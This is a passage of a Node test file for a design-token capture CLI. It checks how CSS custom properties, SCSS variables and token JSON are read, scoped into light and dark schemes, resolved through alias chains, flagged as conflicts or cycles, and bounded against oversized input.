// capture-code: a codebase's declared design tokens, read as text into the bundle capture-figma takes.
//   node --test "fixtures/capture/*.test.mjs"
// Each case plants one tree (from the trees module beside this file, or written in the case) in
// os.tmpdir() and runs the real CLI on it. What is asserted is exact: the value, the line it was
// read from, the scope it was declared in, and for everything not carried the list it is named in.
// The round trips feed the bundle to the real capture-figma and check that every key landed in the
// lock. The last cases scan the script's own source: it may read a codebase and must never run one.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { TREES, plant } from './capture-code.trees.mjs';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.join(HERE, '..', '..');
const CLI = path.join(ROOT, 'scripts', 'capture-code.mjs');
const FIGMA = path.join(ROOT, 'scripts', 'capture-figma.mjs');
const TRACE = /^\s+at .+:\d+:\d+\)?$/m;
const AS_ROOT = typeof process.getuid === 'function' && process.getuid() === 0;   // a root user opens what chmod closed

// One run: the tree planted, the CLI spawned with a time limit (a reader that loops is a failure,
// not a hang), the bundle parsed when one was written. `then` sees the folders before they go.
// Whatever the case, the exit is 0, 2 or 6 and no stack trace is printed: this script has no finding.
function run(tree, { args = [], before = () => {}, then = () => null, out = (dir, outDir) => path.join(outDir, 'capture.json'), root = (dir) => dir, env = {} } = {}) {
  const dir = plant(tree);
  const outDir = mkdtempSync(path.join(tmpdir(), 'capture-code-out-'));
  try {
    before(dir, outDir);
    const outPath = out(dir, outDir);
    const r = spawnSync(process.execPath, [CLI, '--root', root(dir), '--out', outPath, ...args], { encoding: 'utf8', timeout: 20000, env: { ...process.env, ...env } });
    assert.equal(r.signal, null, 'the reader did not finish in time');
    assert.ok([0, 2, 6].includes(r.status), `exit ${r.status}: ${r.stderr}`);
    assert.doesNotMatch(r.stderr, TRACE, 'a stack trace is not a message');
    let bytes = null; let capture = null;
    try { bytes = readFileSync(outPath, 'utf8'); capture = JSON.parse(bytes); } catch { /* nothing was written there, or what is there is not a bundle */ }
    return { status: r.status, stdout: r.stdout, stderr: r.stderr, bytes, capture, defs: capture?.variableDefs ?? null, code: capture?.codeCapture ?? null, extra: then(dir, outPath, outDir) };
  } finally {
    rmSync(dir, { recursive: true, force: true });
    rmSync(outDir, { recursive: true, force: true });
  }
}
const row = (e) => ({ name: e.name, line: e.line, scope: e.scope, value: e.value ?? null, tier: e.tier ?? null, key: e.key ?? null });
const rows = (code, file) => code.entries.filter((e) => e.file === file).map(row);
const names = (code) => code.entries.map((e) => e.name);
const entry = (r, name) => r.code.entries.find((e) => e.name === name);
const why = (r, name) => entry(r, name)?.notMapped?.reason ?? '';
const ok = (r) => assert.equal(r.status, 0, r.stderr);
const inRoot = (...lines) => ({ 't.css': [':root {', ...lines.map((l) => `  ${l}`), '}'] });

// ---------------------------------------------------------------- CSS custom properties
test('plain CSS: every declaration with its value, its line, its scope, and the family its name picks', () => {
  const r = run(TREES.plainCss);
  ok(r);
  assert.deepEqual(rows(r.code, 'src/tokens.css'), [
    { name: '--color-background', line: 3, scope: ':root', value: '#F7F6F3', tier: 'measured', key: 'color/light/background' },
    { name: '--color-text', line: 4, scope: ':root', value: '#1C1B18', tier: 'measured', key: 'color/light/text' },
    { name: '--space-4', line: 5, scope: ':root', value: '16px', tier: 'measured', key: 'spacing/space-4' },
    { name: '--radius-control', line: 6, scope: ':root', value: '8px', tier: 'measured', key: 'radius/control' },
    { name: '--shadow-raised', line: 7, scope: ':root', value: '0 1px 2px rgba(0, 0, 0, 0.06)', tier: 'measured', key: 'elevation/raised' },
    { name: '--duration-fast', line: 8, scope: ':root', value: '150ms', tier: 'measured', key: 'duration/fast' },
    { name: '--ease-standard', line: 9, scope: ':root', value: 'cubic-bezier(0.2, 0, 0, 1)', tier: 'measured', key: 'easing/standard' },
    { name: '--z-overlay', line: 10, scope: ':root', value: '1000', tier: 'measured', key: 'z-index/overlay' },
    { name: '--card-gap', line: 11, scope: ':root', value: '12px', tier: 'measured', key: null },
  ]);
  assert.deepEqual(r.defs, {
    'color/light/background': '#F7F6F3',
    'color/light/text': '#1C1B18',
    'duration/fast': '150ms',
    'easing/standard': 'cubic-bezier(0.2, 0, 0, 1)',
    'elevation/raised': '0 1px 2px rgba(0, 0, 0, 0.06)',
    'radius/control': '8px',
    'spacing/space-4': '16px',
    'z-index/overlay': '1000',
  });
});

test('a name that fits no family is listed as unclassified with its line, never forced into one', () => {
  const r = run(TREES.plainCss);
  ok(r);
  assert.deepEqual(r.code.unclassified.map((u) => [u.name, u.file, u.line, u.scope, u.value]), [['--card-gap', 'src/tokens.css', 11, ':root', '12px']]);
  assert.match(r.code.unclassified[0].reason, /no family/);
});

test('light and dark scopes: a name declared in two scopes is two entries, each in its scheme', () => {
  const r = run(TREES.lightDark);
  ok(r);
  assert.deepEqual(rows(r.code, 'app/theme.css'), [
    { name: '--background', line: 2, scope: ':root, :host', value: '#ffffff', tier: 'measured', key: 'color/light/background' },
    { name: '--accent', line: 3, scope: ':root, :host', value: '#0f5132', tier: 'measured', key: 'color/light/accent' },
    { name: '--background', line: 6, scope: '.dark', value: '#101010', tier: 'measured', key: 'color/dark/background' },
    { name: '--accent', line: 9, scope: '[data-theme="dark"]', value: '#7ee2a8', tier: 'measured', key: 'color/dark/accent' },
    { name: '--surface', line: 13, scope: '@media (prefers-color-scheme: dark) :root', value: '#1a1a1a', tier: 'measured', key: 'color/dark/surface' },
    { name: '--surface', line: 17, scope: 'html', value: '#fafafa', tier: 'measured', key: 'color/light/surface' },
    { name: '--accent', line: 20, scope: '[data-theme="ocean"]', value: null, tier: null, key: null },
    { name: '--accent', line: 23, scope: '.card', value: null, tier: null, key: null },
  ]);
  assert.deepEqual(r.defs, {
    'color/dark/accent': '#7ee2a8',
    'color/dark/background': '#101010',
    'color/dark/surface': '#1a1a1a',
    'color/light/accent': '#0f5132',
    'color/light/background': '#ffffff',
    'color/light/surface': '#fafafa',
  });
});

test('a named theme and a component scope are kept with their scope and their text, and say why they reach no lock slot', () => {
  const r = run(TREES.lightDark);
  ok(r);
  const kinds = Object.fromEntries(r.code.entries.map((e) => [`${e.name}@${e.line}`, e.scopeKind]));
  assert.deepEqual(kinds, { '--background@2': 'light', '--accent@3': 'light', '--background@6': 'dark', '--accent@9': 'dark', '--surface@13': 'dark', '--surface@17': 'light', '--accent@20': 'theme', '--accent@23': 'local' });
  for (const [line, raw] of [[20, '#0077b6'], [23, '#ff0000']]) {
    const e = r.code.entries.find((x) => x.line === line);
    assert.equal(e.status, 'scope');
    assert.equal(e.raw, raw);
    assert.equal(e.notMapped.why, 'scope');
    assert.match(e.notMapped.reason, /light and dark/);
  }
  assert.equal(r.code.counts.otherScopes, 2);
});

// One line per way of writing a scope. What is not the light or the dark scheme with certainty is
// kept as another scope and carries nothing.
const SCOPES = [
  ['.light { --color-s01: #010101; }', ['light']],
  ['[data-mode="dark"] { --color-s02: #010101; }', ['dark']],
  ['[data-color-scheme="dark"] { --color-s03: #010101; }', ['dark']],
  ['@media (prefers-color-scheme: light) { :root { --color-s04: #010101; } }', ['light']],
  ['@media (prefers-color-scheme: light) { .dark { --color-s05: #010101; } }', ['local']],
  ['@media (prefers-color-scheme: dark) { [data-theme="light"] { --color-s06: #010101; } }', ['local']],
  ['@media (prefers-color-scheme: dark) { .light { --color-s07: #010101; } }', ['local']],
  ['@container (min-width: 1px) { :root { --color-s08: #010101; } }', ['conditional']],
  ['@unknown-rule { :root { --color-s09: #010101; } }', ['local']],
  [':root.dark { --color-s10: #010101; }', ['dark']],
  ['html[data-theme="dark"] { --color-s11: #010101; }', ['dark']],
  [':root:not(.dark) { --color-s12: #010101; }', ['local']],
  ['@media (prefers-color-scheme: dark) { @media (prefers-color-scheme: light) { :root { --color-s13: #010101; } } }', ['conditional']],
  ['@media screen and (prefers-color-scheme: dark) { :root { --color-s14: #010101; } }', ['conditional']],
  ['@layer theme { .dark { --color-s15: #010101; } }', ['dark']],
  [':root, .card { --color-s16: #010101; }', ['local', 'light']],
  ['[data-theme="ocean"] { --color-s17: #010101; }', ['theme']],
  ['@media (prefers-color-scheme: dark) { .dark { --color-s18: #010101; } }', ['dark']],
  ['@supports (color: oklch(0 0 0)) { .dark { --color-s19: #010101; } }', ['conditional']],
  [':host { --color-s20: #010101; }', ['light']],
  ['.dark .card { --color-s21: #010101; }', ['local']],
];
test('scopes: each way of writing one is the light scheme, the dark scheme, or a scope a lock does not hold', () => {
  const r = run({ 'scopes.css': SCOPES.map(([line]) => line) });
  ok(r);
  for (const [line, kinds] of SCOPES) {
    const name = /--color-s\d+/.exec(line)[0];
    assert.deepEqual(r.code.entries.filter((e) => e.name === name).map((e) => e.scopeKind), kinds, line);
  }
  const key = (kind, n) => `color/${kind}/s${n}`;
  assert.deepEqual(Object.keys(r.defs), [...['02', '03', '10', '11', '15', '18'].map((n) => key('dark', n)), ...['01', '04', '16', '20'].map((n) => key('light', n))]);
  assert.deepEqual(r.code.entries.filter((e) => e.name === '--color-s16').map((e) => e.scope), ['.card', ':root'], 'a selector list that names two kinds is two scopes, each with its own selectors');
});

test('a declaration under @supports, under a width query, or in a nested rule keeps that scope and does not replace the plain one', () => {
  const r = run(TREES.conditions);
  ok(r);
  assert.deepEqual(rows(r.code, 'main.css'), [
    { name: '--color-accent', line: 2, scope: ':root', value: '#0f5132', tier: 'measured', key: 'color/light/accent' },
    { name: '--color-accent', line: 6, scope: '@supports (color: oklch(0 0 0)) :root', value: null, tier: null, key: null },
    { name: '--color-panel', line: 11, scope: '.theme .panel', value: null, tier: null, key: null },
    { name: '--space-gutter', line: 16, scope: '@media (min-width: 768px) :root', value: null, tier: null, key: null },
  ]);
  assert.deepEqual(r.code.entries.map((e) => e.scopeKind), ['light', 'conditional', 'local', 'conditional']);
  assert.deepEqual(r.defs, { 'color/light/accent': '#0f5132' });
});

test('text that looks like a declaration inside a comment, a string or a url() is not one', () => {
  const r = run(TREES.lookalikes);
  ok(r);
  assert.deepEqual(names(r.code), ['--color-real', '--font-label-family', '--icon', '--color-after']);
  assert.deepEqual(r.code.entries.map((e) => e.line), [3, 4, 6, 11], 'lines are counted through comments and strings');
  assert.equal(r.code.entries[1].value, '"Inter; --color-fake: #222222"');
  assert.equal(r.code.entries[3].scope, '.after');
  assert.deepEqual(r.defs, { 'color/light/real': '#111111' });
});

test('strings and escapes: an escaped quote does not end a string, an escaped line break is counted, an escaped semicolon ends nothing', () => {
  const r = run({ 's.css': [
    ':root {',
    '  --font-a-family: "A \\" ; --color-fake1: #111111";',
    '  --font-b-family: "two \\',
    'lines";',
    '  --color-after: #222222;',
    '  --shadow-esc: 0 0 0 \\; --color-fake2: #333333;',
    '  --color-last: #444444;',
    '  --odd: a \\',
    'b;',
    '  --color-end: #555555;',
    '}',
  ] });
  ok(r);
  assert.deepEqual(r.code.entries.map((e) => [e.name, e.line]), [['--font-a-family', 2], ['--font-b-family', 3], ['--color-after', 5], ['--shadow-esc', 6], ['--color-last', 7], ['--odd', 8], ['--color-end', 10]]);
  assert.deepEqual(r.defs, { 'color/light/after': '#222222', 'color/light/end': '#555555', 'color/light/last': '#444444' });
});

test('CRLF line ends: lines are counted once each, and an escaped line break inside a string stays inside it', () => {
  const lines = [':root {', '  --font-a-family: "In\\', '--color-fake: #111111; ter";', '  --color-b: #222222;', '}'];
  const r = run({ 'crlf.css': [lines.join('\r\n')] });
  ok(r);
  assert.deepEqual(r.code.entries.map((e) => [e.name, e.line]), [['--font-a-family', 2], ['--color-b', 4]]);
  assert.deepEqual(r.defs, { 'color/light/b': '#222222' });
});

// ---------------------------------------------------------------- references
test('an alias chain resolves hop by hop: each entry is derived and names the declaration it read, with its file and line', () => {
  const r = run(TREES.aliasChain);
  ok(r);
  const button = entry(r, '--color-button');
  assert.deepEqual(row(button), { name: '--color-button', line: 5, scope: ':root', value: '#3b82f6', tier: 'derived', key: 'color/light/button' });
  assert.equal(button.raw, 'var(--action)');
  assert.deepEqual(button.chain, [{ name: '--action', file: 'tokens.css', line: 4, scope: ':root' }]);
  assert.deepEqual(entry(r, '--action').chain, [{ name: '--brand', file: 'tokens.css', line: 3, scope: ':root' }]);
  assert.deepEqual(entry(r, '--brand').chain, [{ name: '--blue-500', file: 'tokens.css', line: 2, scope: ':root' }]);
  const literal = entry(r, '--blue-500');
  assert.equal(literal.tier, 'measured');
  assert.equal(literal.chain, undefined, 'a literal has no chain');
  const focus = entry(r, '--shadow-focus');
  assert.deepEqual(row(focus), { name: '--shadow-focus', line: 8, scope: ':root', value: '0 0 0 2px #3b82f6', tier: 'derived', key: 'elevation/focus' });
  assert.deepEqual(focus.chain.map((h) => h.name), ['--brand']);
});

test('a reference to nothing is listed as unresolved: no value, no key, never an empty string, and a fallback is recorded, not used', () => {
  const r = run(TREES.aliasChain);
  ok(r);
  assert.deepEqual(r.code.unresolved, [
    { name: '--color-ghost', file: 'tokens.css', line: 6, scope: ':root', reference: '--missing', reason: 'not declared in the tree' },
    { name: '--color-soft', file: 'tokens.css', line: 7, scope: ':root', reference: '--also-missing', reason: 'not declared in the tree', fallback: '#eeeeee' },
  ]);
  for (const name of ['--color-ghost', '--color-soft']) {
    const e = entry(r, name);
    assert.equal(e.status, 'unresolved');
    assert.equal('value' in e, false, `${name} carries a value`);
    assert.equal('key' in e, false, `${name} carries a key`);
  }
  assert.deepEqual(Object.keys(r.defs), ['color/light/action', 'color/light/blue-500', 'color/light/brand', 'color/light/button', 'elevation/focus']);
  for (const v of Object.values(r.defs)) assert.notEqual(String(v).trim(), '');
  assert.doesNotMatch(r.bytes, /"value": ""/);
});

test('a var() inside a fallback belongs to the fallback; one inside a quoted string is text; one in capitals is a reference', () => {
  const r = run(inRoot('--b: #111111;', '--color-a: var(--missing, var(--b));', '--font-x-family: "var(--b)";', '--shadow-upper: 0 0 0 1px VAR(--b);', '--color-ok: #00aa00;',
    '--color-q: var(--missing, "(");', '--color-fb: var(--b, var(--missing));'));
  ok(r);
  assert.equal(r.defs['color/light/fb'], '#111111', 'a reference that resolves does not need its fallback');
  assert.equal(entry(r, '--color-q').status, 'resolved', 'a var() that never closes outside its strings is text');
  assert.match(why(r, '--color-q'), /not one colour/);
  assert.deepEqual(r.code.unresolved, [{ name: '--color-a', file: 't.css', line: 3, scope: ':root', reference: '--missing', reason: 'not declared in the tree', fallback: 'var(--b)' }]);
  assert.equal(entry(r, '--font-x-family').value, '"var(--b)"');
  assert.equal(entry(r, '--font-x-family').tier, 'measured');
  assert.equal(r.defs['elevation/upper'], '0 0 0 1px #111111');
});

test('a var() written against other characters is unresolved: CSS does not join a variable to the text beside it', () => {
  const r = run(inRoot('--n: 4;', '--radius-a: var(--n)px;', '--color-b: #var(--n);', '--radius-c: calc(var(--n) * 1px);', '--color-ok: #00aa00;'));
  ok(r);
  assert.deepEqual(r.code.unresolved.map((u) => [u.name, u.reference]), [['--radius-a', '--n'], ['--color-b', '--n']]);
  assert.match(r.code.unresolved[0].reason, /does not join/);
  assert.equal(entry(r, '--radius-c').value, 'calc(4 * 1px)');
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
});

test('a dark alias reads the dark declaration of what it points at, and the light one where dark has none', () => {
  const r = run({ 't.css': [
    ':root {', '  --ink: #111111;', '  --paper: #ffffff;', '  --color-text: var(--ink);', '}',
    '.dark {', '  --ink: #eeeeee;', '  --color-text: var(--ink);', '  --color-page: var(--paper);', '}',
    '[data-theme="dark"] {', '  --color-edge: var(--ink);', '}',
  ] });
  ok(r);
  assert.equal(r.defs['color/light/text'], '#111111');
  assert.equal(r.defs['color/dark/text'], '#eeeeee');
  assert.equal(r.defs['color/dark/page'], '#ffffff');
  assert.equal(r.defs['color/dark/edge'], '#eeeeee', 'a second dark scope reads the dark declaration, not the light one');
  assert.deepEqual(entry(r, '--color-page').chain, [{ name: '--paper', file: 't.css', line: 3, scope: ':root' }]);
  assert.deepEqual(r.code.darkNotCarried, [], 'the dark scheme declares --color-text itself');
});

// Which element carries a dark scope is not in the text. On the root element a light alias sees
// the dark value of what it points at; on any other element it does not.
test('a dark alias that goes through a light declaration to a name dark declares again is unresolved, not given either value', () => {
  const r = run({ 't.css': [':root { --a: var(--b); --b: #ffffff; --color-x: var(--a); }', 'html.dark { --b: #000000; --color-y: var(--a); }'] });
  ok(r);
  assert.equal(r.defs['color/light/x'], '#ffffff');
  assert.equal('color/dark/y' in r.defs, false);
  assert.deepEqual(r.code.unresolved.map((u) => [u.name, u.reference]), [['--color-y', '--a']]);
  assert.match(r.code.unresolved[0].reason, /--b.*which element/);
  assert.deepEqual(r.code.darkNotCarried.map((d) => [d.name, d.through]), [['--a', '--b'], ['--color-x', '--b']], 'and the light values that reach --b, at any distance, are not copied into dark');
});

test('a light value that would differ in the dark scheme through an alias is not copied into dark: it is listed', () => {
  const r = run({ 't.css': [':root { --bg: #ffffff; --color-surface: var(--bg); --radius-card: 8px; }', '[data-theme="dark"] { --bg: #000000; }'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/dark/bg': '#000000', 'color/light/bg': '#ffffff', 'color/light/surface': '#ffffff', 'radius/card': '8px' });
  assert.deepEqual(r.code.darkNotCarried, [{ name: '--color-surface', file: 't.css', line: 1, scope: ':root', key: 'color/light/surface', through: '--bg' }]);
  assert.equal(entry(r, '--color-surface').darkNotCarried, '--bg');
  assert.equal(r.code.counts.darkNotCarried, 1);
});

test('an alias cycle is reported once with its members, whatever points into it, and the run ends', () => {
  const r = run({ 'tokens.css': [...TREES.aliasCycle['tokens.css'].slice(0, -1), '  --color-second: var(--c);', '  --color-third: var(--color-second);', '}'] });
  ok(r);
  assert.deepEqual(r.code.cycles, [[
    { name: '--a', file: 'tokens.css', line: 2, scope: ':root' },
    { name: '--b', file: 'tokens.css', line: 3, scope: ':root' },
    { name: '--c', file: 'tokens.css', line: 4, scope: ':root' },
  ]]);
  assert.deepEqual(r.code.entries.map((e) => [e.name, e.status]), [['--a', 'cycle'], ['--b', 'cycle'], ['--c', 'cycle'], ['--color-loop', 'unresolved'], ['--color-fine', 'resolved'], ['--color-second', 'unresolved'], ['--color-third', 'unresolved']]);
  for (const u of r.code.unresolved) assert.match(u.reason, /cycle/);
  assert.deepEqual(r.defs, { 'color/light/fine': '#123456' });
  assert.deepEqual(run(inRoot('--color-self: var(--color-self);', '--color-ok: #00aa00;')).code.cycles, [[{ name: '--color-self', file: 't.css', line: 2, scope: ':root' }]]);
  const entered = run(inRoot('--color-early: var(--c);', '--a: var(--b);', '--b: var(--c);', '--c: var(--a);', '--color-ok: #00aa00;'));
  assert.deepEqual(entered.code.cycles.map((c) => c.map((m) => m.name)), [['--a', '--b', '--c']], 'a cycle starts at its first member, wherever the walk came in');
});

// ---------------------------------------------------------------- one name, one value: never a winner
// An evaluator's three inputs come first. Each used to carry the value of the declaration that
// stood nearest; which stylesheet a page loads last, and which layer wins, is not in the text.
test('a name declared in a layer and outside it is a conflict, and what refers to it is not carried', () => {
  const r = run({ 't.css': ['@layer base { :root { --brand: #0000ff; --color-primary: var(--brand); } }', ':root { --brand: #ff0000; }'] });
  assert.equal(r.status, 6, 'nothing reaches a lock slot');
  assert.equal(r.defs, null);
  assert.deepEqual(r.code.unresolved, [{ name: '--color-primary', file: 't.css', line: 1, scope: '@layer base :root', reference: '--brand', reason: 'declared 2 times with different values (t.css:1, t.css:2)' }]);
  assert.deepEqual(r.code.conflicts, [{ key: 'color/light/brand', declarations: [
    { name: '--brand', file: 't.css', line: 1, scope: '@layer base :root', value: '#0000ff' },
    { name: '--brand', file: 't.css', line: 2, scope: ':root', value: '#ff0000' },
  ] }]);
});

test('a name declared under :root and under html is a conflict: the rule beside the reference is not the winner', () => {
  const r = run({ 't.css': [':root { --b: #ff0000; }', 'html { --b: #0000ff; --color-a: var(--b); --color-ok: #00aa00; }'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.match(why(r, '--color-a'), /--b declared 2 times with different values/);
});

test('a token path with two values in two token files is a conflict: the file of the alias is not the winner', () => {
  const r = run({
    'a.tokens.json': ['{"color":{"brand":{"$value":"#111111"},"primary":{"$value":"{color.brand}"},"ok":{"$value":"#00aa00"}}}'],
    'b.tokens.json': ['{"color":{"brand":{"$value":"#222222"}}}'],
  });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.match(why(r, 'color.primary'), /declared 2 times with different values \(a\.tokens\.json:1, b\.tokens\.json:1\)/);
  assert.deepEqual(r.code.conflicts.map((c) => c.key), ['color/light/brand']);
});

// Found on real work: a root that holds several systems.
test('a reference to a name with two values is unresolved and names both, even when one sits in the same file', () => {
  const r = run({
    'one/app.css': [':root {', '  --brand: #0f5132;', '  --color-button: var(--brand);', '}'],
    'two/app.css': [':root {', '  --brand: #b00020;', '}'],
  });
  assert.equal(r.status, 6, 'nothing reaches a lock slot, so this is not a pass');
  assert.deepEqual(r.code.unresolved, [{ name: '--color-button', file: 'one/app.css', line: 3, scope: ':root', reference: '--brand',
    reason: 'declared 2 times with different values (one/app.css:2, two/app.css:2)' }]);
  assert.equal(r.defs, null);
  assert.equal(r.code.conflicts.length, 1);
});

test('two declarations in one rule are a conflict as well: no order is weighed, not even this one', () => {
  const r = run(inRoot('--color-twice: #111111;', '--color-twice: #222222;', '--color-ref: var(--color-twice);', '--color-ok: #00aa00;'));
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.deepEqual(r.code.conflicts.map((c) => [c.key, c.declarations.map((d) => d.line)]), [['color/light/twice', [2, 3]]]);
  assert.match(why(r, '--color-ref'), /declared 2 times/);
});

test('one name in one scope with two values is a conflict and reaches no lock slot; the same value twice is one', () => {
  const r = run(TREES.conflict);
  ok(r);
  assert.equal(r.code.entries.filter((e) => e.name === '--color-bg').length, 2, 'both declarations are kept');
  assert.deepEqual(r.code.conflicts, [{ key: 'color/light/bg', declarations: [
    { name: '--color-bg', file: 'a.css', line: 2, scope: ':root', value: '#ffffff' },
    { name: '--color-bg', file: 'b.css', line: 2, scope: ':root', value: '#fefefe' },
  ] }]);
  assert.deepEqual(r.defs, { 'color/light/same': '#abcabc' });
});

test('two names that reach one lock slot with two values are a conflict, and the slot is not carried', () => {
  const r = run(inRoot('--background: #ffffff;', '--color-background: #eeeeee;', '--color-ok: #00aa00;'));
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.deepEqual(r.code.conflicts.map((c) => [c.key, c.declarations.map((d) => d.name)]), [['color/light/background', ['--background', '--color-background']]]);
  assert.equal(entry(r, '--background').notMapped.why, 'conflict');
});

test('two dark scopes that give one name two values settle nothing for what refers to it', () => {
  const r = run({ 't.css': ['.dark { --x: #111111; --color-y: var(--x); }', '[data-theme="dark"] { --x: #222222; }', ':root { --color-ok: #00aa00; }'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.match(why(r, '--color-y'), /declared 2 times/);
});

test('a name with two values that fit two families, or a family and none, is not settled: neither is carried', () => {
  const r = run({ 'a.css': [':root { --x: #ffffff; --radius-y: 4px; --color-ok: #00aa00; }'], 'b.css': [':root { --x: 4px; --radius-y: 1rem; }'] });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.match(why(r, '--x'), /--x declared 2 times with different values \(a\.css:1, b\.css:1\): the name is not settled/);
  assert.match(r.code.entries.find((e) => e.name === '--radius-y' && e.file === 'a.css').notMapped.reason, /--radius-y declared 2 times/);
  assert.equal(r.code.counts.notSettled, 2);
});

test('a declaration that could not be read unsettles its name: nothing that refers to it is carried', () => {
  const r = run({
    'a.css': [':root { --b: #111111; --color-a: var(--b); --color-ok: #00aa00; }'],
    'b.css': [':root { --b: ; }'],
    'v.scss': ['$bg: #ffffff;', '@if $dark {', '  $bg: #000000;', '}', '$color-page: $bg;', '.x {', '  $bg: #333333 !global;', '}'],
  });
  ok(r);
  assert.deepEqual(r.defs, { 'color/light/ok': '#00aa00' });
  assert.match(why(r, '--color-a'), /--b has a declaration that was not read \(b\.css:1\)/);
  assert.match(why(r, '$color-page'), /\$bg has a declaration that was not read/);
  const read = r.code.entries.find((e) => e.name === '--b' && e.file === 'a.css');
  assert.equal(read.value, '#111111');
  assert.deepEqual(read.notMapped, { why: 'not-settled', reason: '--b has a declaration that was not read (b.css:1): the name is not settled, so no declaration of it is carried' });
  assert.equal(r.code.counts.notSettled, 2, 'the declarations of --b and $bg that were read');
  assert.deepEqual(r.code.entries.filter((e) => e.status === 'not-read').map((e) => [e.name, e.file, e.line]), [['--b', 'b.css', 1], ['$bg', 'v.scss', 3], ['$bg', 'v.scss', 7]]);
  assert.equal(r.code.counts.declarationsNotRead, 3);
});

// ---------------------------------------------------------------- bounds
// A tree is read as it is found, so a file written to stall the reader has to end like any other.
test('items over a limit are set aside by name and the read goes on: a value, a name, a selector, a chain', () => {
  const longName = `--color-${'n'.repeat(92)}`;   // 100 characters
  const selector200 = `:root${',html'.repeat(3)}${',:root'.repeat(30)}`;
  const r = run({
    'a-parens.css': [`:root { --x: ${'('.repeat(600000)}`],
    'b-long.scss': [`$deep: calc${'('.repeat(100000)}1px${')'.repeat(100000)};`, `$x: ${'a'.repeat(100000)};`],
    'c-page.html': ['<style>p { margin: 0; }</style>', '<style x'.repeat(100000)],
    'd-vars.css': [`:root{--y:${'var('.repeat(50000)}`],
    'e-refs.css': [`:root{--a:1;--z:${'var(--a) '.repeat(110000)}}`],
    'f-name.css': [`:root { ${longName}: #010101; ${longName}x: #020202; }`],
    'g-value.css': [`:root { --w1: ${'w'.repeat(1000)}; --w2: ${'w'.repeat(1001)}; }`],
    'h-selector.css': [`${selector200} { --color-in: #030303; }`, `${selector200},html { --color-cut: #040404; }`],
    'i.tokens.json': [JSON.stringify({ color: { ['p'.repeat(95)]: { $value: '#050505' }, ['q'.repeat(94)]: { $value: '#060606' }, wide: { $value: 'w'.repeat(1001) } } })],
    'tokens.css': [':root { --color-ok: #00aa00; }'],
  });
  ok(r);
  assert.deepEqual(r.code.notRead.filter((n) => n.file === 'i.tokens.json').map((n) => n.what.replace(/^.*: /, '')), ['a name over 100 characters is not read', 'a value over 1000 characters is not read as a token']);
  assert.equal(r.code.complete, true, 'none of these stops the read');
  assert.deepEqual(r.defs, { [`color/light/${'n'.repeat(92)}`]: '#010101', 'color/light/in': '#030303', 'color/light/ok': '#00aa00', [`color/light/${'q'.repeat(94)}`]: '#060606' }, 'a name of 100 characters is read, in a stylesheet and in a token file');
  const said = Object.fromEntries(r.code.notRead.map((n) => [n.file, n.what]));
  assert.match(said['a-parens.css'], /--x: the file ends inside this declaration/);
  assert.match(said['d-vars.css'], /--y: the file ends inside this declaration/);
  assert.match(said['e-refs.css'], /--z: a value over 1000 characters/);
  assert.match(said['f-name.css'], /a name over 100 characters is not read/);
  assert.match(said['g-value.css'], /--w2: a value over 1000 characters/);
  assert.deepEqual(r.code.notRead.filter((n) => n.file === 'b-long.scss').map((n) => n.line), [1, 2]);
  assert.equal(entry(r, '--w1').value.length, 1000, 'a value of exactly the limit is read');
  assert.equal(entry(r, '--color-cut').scopeKind, 'local');
  assert.match(why(r, '--color-cut'), /selector over 200 characters/);
  assert.ok(entry(r, '--color-cut').scope.length <= 201);
  assert.ok(r.bytes.length < 200000, `the bundle is ${r.bytes.length} bytes for items that were set aside`);
});

test('the chain bound is 16 references from the literal, in either order of the lines', () => {
  const chain = ['--c0: #123456;', ...Array.from({ length: 18 }, (_, i) => `--c${i + 1}: var(--c${i});`)];
  for (const lines of [chain, [...chain].reverse()]) {
    const r = run(inRoot(...lines));
    ok(r);
    assert.equal(r.code.limits.maxHops, 16);
    assert.deepEqual(Object.keys(r.defs).sort(), Array.from({ length: 17 }, (_, i) => `color/light/c${i}`).sort(), 'c0 to c16 resolve, each one reference further');
    for (const name of ['--c17', '--c18']) {
      assert.equal(entry(r, name).status, 'unresolved');
      assert.match(why(r, name), /over 16 deep and is not followed/);
    }
  }
});

test('a long alias chain and one name declared thousands of times stay small: the bundle grows with the text, not with its square', () => {
  const deep = 2000;
  const chain = run({ 'chain.css': [':root {', ...Array.from({ length: deep }, (_, i) => `  --c${i}: var(--c${i + 1});`), `  --c${deep}: #123456;`, '  --color-ok: #00aa00;', '}'] });
  ok(chain);
  assert.equal(chain.defs[`color/light/c${deep - 1}`], '#123456', 'the short end of the chain still resolves');
  assert.equal(entry(chain, '--c0').status, 'unresolved');
  assert.ok(chain.bytes.length < 1000 * deep, `a chain of ${deep} gave a bundle of ${chain.bytes.length} bytes: over 1000 an entry`);
  const many = 4000;
  const fan = run({ 'fan.css': [':root {', ...Array.from({ length: many }, (_, i) => `--a:${i}px;`), ...Array.from({ length: many }, (_, i) => `--b${i}:var(--a);`), '--color-ok: #00aa00;', '}'] });
  ok(fan);
  assert.match(why(fan, '--b7'), /--a declared 4000 times with different values \(fan\.css:2, fan\.css:3, fan\.css:4, and 3997 more\)/);
  assert.ok(fan.bytes.length < 1000 * 2 * many, `${many} declarations and ${many} references gave a bundle of ${fan.bytes.length} bytes: over 1000 an entry`);
});

test('more than 8 references in a value, and a value that passes the limit once they are filled in, are unresolved', () => {
  const r = run(inRoot('--n: 0;', `--shadow-eight: ${'var(--n) '.repeat(3)}#000000, ${'var(--n) '.repeat(3)}#000000, ${'var(--n) '.repeat(2)}#000000;`,
    `--shadow-nine: ${'var(--n) '.repeat(9)};`, `--long: ${'x'.repeat(400)};`, '--triple: var(--long) var(--long) var(--long);'));
  ok(r);
